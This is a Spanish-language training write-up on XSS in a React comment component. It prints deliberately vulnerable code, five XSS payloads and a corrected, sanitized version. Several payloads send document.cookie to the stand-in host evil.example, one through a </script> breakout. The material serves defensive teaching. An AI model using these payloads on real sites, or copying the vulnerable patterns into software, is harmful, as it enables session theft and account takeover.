# Objetivo 7 — Ejercicio de Defensa React: `dangerouslySetInnerHTML` y URLs peligrosas

## Consigna

React escapa por defecto todo lo que se renderiza con llaves `{ }`, pero ofrece varias "puertas traseras" que reintroducen XSS. El componente de comentarios de una app React de Bitsion **las usa todas**.

1. Identificar todos los puntos vulnerables (hay al menos **CINCO**) y clasificarlos: HTML inyectado, URL con esquema `javascript:`, acceso directo al DOM, evaluación de código y datos de estado inicial incrustados en el HTML.
2. Para cada uno, un **payload** y por qué React no lo bloquea. ¿Por qué React no filtra `href="javascript:..."` y qué advertencia emite?
3. Reescribir el componente corregido:
   - Renderizar texto con `{ }` en lugar de `dangerouslySetInnerHTML`.
   - Si hace falta HTML enriquecido, sanitizar con **DOMPurify** (config restrictiva) justo antes de renderizar.
   - Validar toda URL de usuario con `new URL()` y aceptar solo `http:` y `https:`.
   - Eliminar `eval`, `new Function` e `innerHTML` sobre refs.
   - Serializar el estado inicial escapando el carácter `<`.
4. Explicar por qué no alcanza con sanitizar una sola vez al **guardar** el dato y por qué conviene sanitizar al **renderizar**.
5. Bonus: ¿cómo cambia el riesgo si el token JWT está en `localStorage` y no en una cookie `HttpOnly`? (relacionado con el Objetivo 1 del Módulo III).

---

## Lo que me dieron (código vulnerable)

`CommentCard.jsx`:

```jsx
useEffect(() => {
  bioRef.current.innerHTML = comment.authorBio;              // (C)
  if (comment.formula) { comment.result = eval(comment.formula); } // (D)
}, [comment]);

return (
  <article>
    <h3>{comment.author}</h3>
    <div dangerouslySetInnerHTML={{ __html: comment.body }} /> {/* (A) */}
    <a href={comment.website}>Sitio web del autor</a>          {/* (B) */}
    <div ref={bioRef} />
  </article>
);
```

`server-render.js`:

```js
window.__INITIAL_STATE__ = ${JSON.stringify(initialState)};   // (E)
```

---

## Los cinco puntos vulnerables

### (A) `dangerouslySetInnerHTML={{ __html: comment.body }}` — **HTML inyectado** (stored XSS)

**Por qué React no lo bloquea:** es la puerta trasera explícita de React; **el nombre es la advertencia**. React inserta `__html` **verbatim**, sin escapar.

**Payload** (`comment.body`):
```html
<img src=x onerror="fetch('https://evil.example/c?'+document.cookie)">
```

### (B) `<a href={comment.website}>` — **URL con esquema `javascript:`**

**Payload** (`comment.website`): `javascript:fetch('https://evil.example/c?'+document.cookie)` → se ejecuta al hacer clic.

**¿Por qué React no filtra `href="javascript:..."` y qué advertencia emite?** React **escapa el texto** de los atributos (para no romper el HTML) pero **no valida el esquema** de una URL: conserva el valor tal cual. Desde React 16.9 emite, **solo en modo desarrollo**, la advertencia:

> *"Warning: A future version of React will block javascript: URLs as a security precaution. Use event handlers instead if you can. If you need to generate unsafe HTML try using dangerouslySetInnerHTML instead."*

En **producción** esa advertencia se elimina y la URL `javascript:` se renderiza clickeable. O sea: React avisa, pero no te protege → hay que validar la URL uno mismo.

### (C) `bioRef.current.innerHTML = comment.authorBio` — **acceso directo al DOM**

**Por qué no lo bloquea:** se sale de React y escribe HTML crudo en el nodo (vía ref). React no interviene en asignaciones manuales a `.innerHTML`.

**Payload** (`authorBio`): `<img src=x onerror=alert(document.domain)>`.

### (D) `eval(comment.formula)` — **evaluación de código**

**Por qué no lo bloquea:** `eval` ejecuta **cualquier** string como JavaScript; nada en React lo frena.

**Payload** (`comment.formula`): `fetch('https://evil.example/c?'+document.cookie)` o `alert(document.cookie)` → ejecuta al montar.

### (E) `window.__INITIAL_STATE__ = ${JSON.stringify(initialState)}` — **estado inicial incrustado en el HTML**

**Por qué no lo bloquea:** esto es **templating de strings en el servidor**, no JSX, así que el escape de React no aplica. `JSON.stringify` produce JSON válido pero **no escapa `<`**, por lo que un valor con `</script>` **cierra el bloque `<script>`** y rompe al HTML.

**Payload** (un campo cualquiera de `initialState` que venga del usuario):
```
</script><script>fetch('https://evil.example/c?'+document.cookie)</script>
```
→ en la página queda: `window.__INITIAL_STATE__ = {"x":"</script><script>...</script>"};` y el navegador cierra el primer `<script>` en el `</script>` inyectado → XSS.

---

## Componente corregido

`CommentCard.jsx`:

```jsx
import { useMemo } from 'react';
import DOMPurify from 'dompurify';

function safeUrl(value) {
  try {
    const u = new URL(value);
    return ['http:', 'https:'].includes(u.protocol) ? u.href : '#';
  } catch {
    return '#';
  }
}

export default function CommentCard({ comment }) {
  // (A) si de verdad se necesita HTML enriquecido: sanitizar AL RENDERIZAR, config restrictiva
  const cleanBody = useMemo(
    () => DOMPurify.sanitize(comment.body, {
      ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
      ALLOWED_ATTR: []
    }),
    [comment.body]
  );

  const website = safeUrl(comment.website);   // (B) validación de URL

  return (
    <article>
      <h3>{comment.author}</h3>

      {/* (A) HTML saneado. Si fuera texto plano, lo ideal: <div>{comment.body}</div> */}
      <div dangerouslySetInnerHTML={{ __html: cleanBody }} />

      {/* (B) URL validada http/https */}
      <a href={website} rel="noopener noreferrer nofollow">Sitio web del autor</a>

      {/* (C) texto plano con llaves; sin innerHTML sobre refs */}
      <div>{comment.authorBio}</div>

      {/* (D) eval ELIMINADO. Si hay que calcular una formula, usar un parser/evaluador seguro
              (ej. una lib de expresiones matematicas), nunca eval/new Function con dato del usuario. */}
    </article>
  );
}
```

`server-render.js`:

```js
export function renderPage(appHtml, initialState) {
  // (E) escapar < (y los separadores de linea JS) para no romper el <script>
  const safeJson = JSON.stringify(initialState)
    .replace(/</g, '\\u003c')
    .replace(/\u2028/g, '\\u2028')
    .replace(/\u2029/g, '\\u2029');

  return `<!DOCTYPE html>
<html>
  <body>
    <div id="root">${appHtml}</div>
    <script>window.__INITIAL_STATE__ = ${safeJson};</script>
    <script src="/bundle.js"></script>
  </body>
</html>`;
}
```

> `appHtml` debe venir del render confiable de React (`renderToString`, que ya escapa). El único punto riesgoso del SSR es el JSON del estado, ya corregido.

---

## 4) ¿Por qué no alcanza con sanitizar una sola vez al guardar?

Conviene sanitizar/codificar **al renderizar** (en el borde de salida), no solo al guardar:

- **Las reglas del sanitizador evolucionan:** se descubren bypasses y vectores de **mutation XSS (mXSS)**. Lo que era "seguro" bajo una versión/config vieja de DOMPurify puede dejar de serlo. Sanitizar al render aplica el **ruleset actual**.
- **El mismo dato se usa en varios contextos** (HTML, atributo, texto, otra app, email). Una única sanitización al guardar "hornea" un solo contexto; el correcto depende de **dónde** se renderiza.
- **El dato puede entrar por otros caminos** (import, DB directa, otra versión de la API) que saltean el saneo de guardado. El render es el **choke point garantizado** justo antes de la salida.
- **Defensa en profundidad:** guardar conservador **y** sanitizar/escapar al renderizar. Si una capa falla, la otra contiene.

## 5) Bonus — JWT en `localStorage` vs cookie `HttpOnly`

- **JWT en `localStorage`:** es **legible por cualquier JS** del origen. Un XSS hace `localStorage.getItem('token')` y lo **exfiltra** → robo del token, replay desde **otra máquina**, persiste más allá de la página/sesión hasta que expire → **toma de cuenta completa**. El XSS escala de "acciones en-sesión" a **robo durable de credencial**.
- **JWT en cookie `HttpOnly`:** el JS **no puede leerla** → el XSS **no puede exfiltrar** el token. Igual puede **abusar la sesión** (peticiones autenticadas same-origin, patrón "no robo la cookie, la uso"), pero no se lleva una credencial portable. Reduce la **exfiltración**, no el abuso en-sesión.
- **Trade-off (liga con Objetivo 1 del Módulo III):** la cookie `HttpOnly` baja el riesgo XSS→robo-de-token pero necesita protección **CSRF** (`SameSite`); `localStorage` evita el CSRF pero queda **totalmente expuesto** al XSS. Para el riesgo de XSS, el token en cookie `HttpOnly` es más seguro.

---

## Lo que deja el ejercicio

- Las "puertas traseras" de React (`dangerouslySetInnerHTML`, `href` con esquema, `ref.innerHTML`, `eval`) **reintroducen XSS**: cada una pide una defensa específica (DOMPurify al render, validar URL con `new URL()`, texto con `{ }`, eliminar `eval`).
- React **avisa** de `javascript:` URLs pero **no las bloquea** en producción → validar el esquema uno mismo.
- El **SSR** necesita escapar `<` (y `U+2028`/`U+2029`) al incrustar el estado inicial, porque ahí no interviene el escape de React.
- Sanitizar **al renderizar** (no solo al guardar) y dónde se **guarda el token** (cookie `HttpOnly` > `localStorage`) definen cuánto impacto real tiene un XSS.
